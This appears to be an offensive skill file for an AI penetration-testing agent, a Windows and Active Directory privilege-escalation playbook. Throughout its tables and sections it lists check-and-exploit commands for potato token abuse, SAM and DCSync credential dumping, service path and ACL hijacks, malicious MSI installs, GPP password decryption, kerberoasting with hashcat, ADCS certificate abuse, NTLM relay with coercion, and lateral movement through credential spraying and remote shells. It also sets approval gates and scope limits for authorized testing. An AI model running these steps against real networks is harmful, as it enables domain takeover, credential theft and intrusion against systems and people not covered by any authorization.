---
name: privesc-windows
description: "Windows & Active Directory privilege escalation board with exploitation steps: token privileges (SeImpersonate->potato, SeBackup/SeRestore), unquoted service paths, weak service ACLs, AlwaysInstallElevated, stored creds (cmdkey/autologon/GPP cpassword), scheduled tasks, ADCS ESC1-8, kerberoast/AS-REP, DACL/RBCD abuse, LAPS, WES-NG kernel. Invoke on a Windows foothold during privesc/lateral; prove escalation by effect."
phase: privesc
offensive: true
tags: [privesc, windows, active-directory, post-exploitation, potato, adcs]
---

# Windows / AD privilege escalation — board + how to exploit each

Run `capability-matrix` first (adapt the checks to Windows). Work cheapest first
(token privileges, stored creds) before kernel exploits. Prove escalation by
**effect** (`whoami` = `nt authority\system` or a Domain Admin; a secret you can
now read), not an exit code.

## Quick sweep

```powershell
whoami /all
systeminfo                      # feed WES-NG offline
# winPEAS / Seatbelt if you can stage them; otherwise the manual checks below.
```

## Local board

| # | Vector | Check | Win | Exploit |
| --- | --- | --- | --- | --- |
| 1 | SeImpersonate/SeAssignPrimaryToken | `whoami /priv` | privilege Enabled (service/IIS/MSSQL accounts) | PrintSpoofer / GodPotato / JuicyPotatoNG → SYSTEM shell |
| 2 | SeBackup/SeRestore | `whoami /priv` | privilege present | `reg save hklm\sam/system` → dump SAM+SYSTEM, secretsdump |
| 3 | unquoted service path | `wmic service get name,pathname,startmode | findstr /i /v """` | space in path + writable dir | drop `C:\Program.exe`, restart service |
| 4 | weak service ACL | `accesschk.exe -uwcqv <user> *` / `sc qc` | `SERVICE_CHANGE_CONFIG` | `sc config svc binPath= "cmd /c ..."` then `sc start` |
| 5 | AlwaysInstallElevated | `reg query HKLM\...\Installer\AlwaysInstallElevated` and HKCU | both = 1 | `msiexec /quiet /i evil.msi` (msfvenom msi payload) |
| 6 | stored creds | `cmdkey /list`; `reg query ...\Winlogon` (DefaultPassword) | credential/autologon | `runas /savecred`, reuse password |
| 7 | GPP cpassword | `findstr /S cpassword \\<dc>\sysvol\*.xml` | cpassword blob | decrypt (gpp-decrypt) — known AES key |
| 8 | scheduled tasks | `schtasks /query /fo LIST /v` | task runs a writable file | overwrite the target script/binary |
| 9 | WES-NG kernel | `wes.py systeminfo.txt` | missing patch + public exploit | compiled local exploit (gate: can bugcheck) |

## Active Directory board

| # | Vector | Check | Win | Exploit |
| --- | --- | --- | --- | --- |
| 10 | Kerberoast | `impacket-GetUserSPNs -request` / `nxc ldap --kerberoasting` | SPN hash | `hashcat -m 13100` → service account |
| 11 | AS-REP roast | `impacket-GetNPUsers -no-pass` | `$krb5asrep$` | `hashcat -m 18200` |
| 12 | ADCS ESC1-8 | `certipy find -vulnerable` | abusable template | `certipy req` for a DA cert → auth |
| 13 | DACL / RBCD | BloodHound | abusable edge (GenericWrite, WriteDACL, AddKeyCredentialLink) | targeted abuse (ntlmrelayx, rbcd.py, Shadow Credentials) |
| 14 | LAPS | `nxc ldap --laps` | readable ms-Mcs-AdmPwd | local admin password |
| 15 | DCSync | `whoami /priv` / BloodHound (GetChanges) | replication rights | `impacket-secretsdump -just-dc` |
| 16 | NTLM relay | `nxc smb --gen-relay-list` (SMB signing off) | a coercible target | `ntlmrelayx` + coercion (PetitPotam/PrinterBug) |

## Lateral movement

- `nxc smb/winrm/mssql <subnet> -u U -p P` to spray a validated credential in
  scope; `evil-winrm`, `impacket-psexec/wmiexec/smbexec`, `impacket-mssqlclient`
  (`enable_xp_cmdshell`) for shells.

## Discipline

- Credential spray > 20 attempts, uploading/executing a binary on the target,
  service restarts, and anything that can crash a host need an approval gate.
- Stay strictly in scope: AD attacks that reach another host are only in-scope if
  that host is authorized.
- Record the winning vector as a finding with the effect (`whoami` = SYSTEM/DA,
  a dumped hash you cracked) and the verify command.
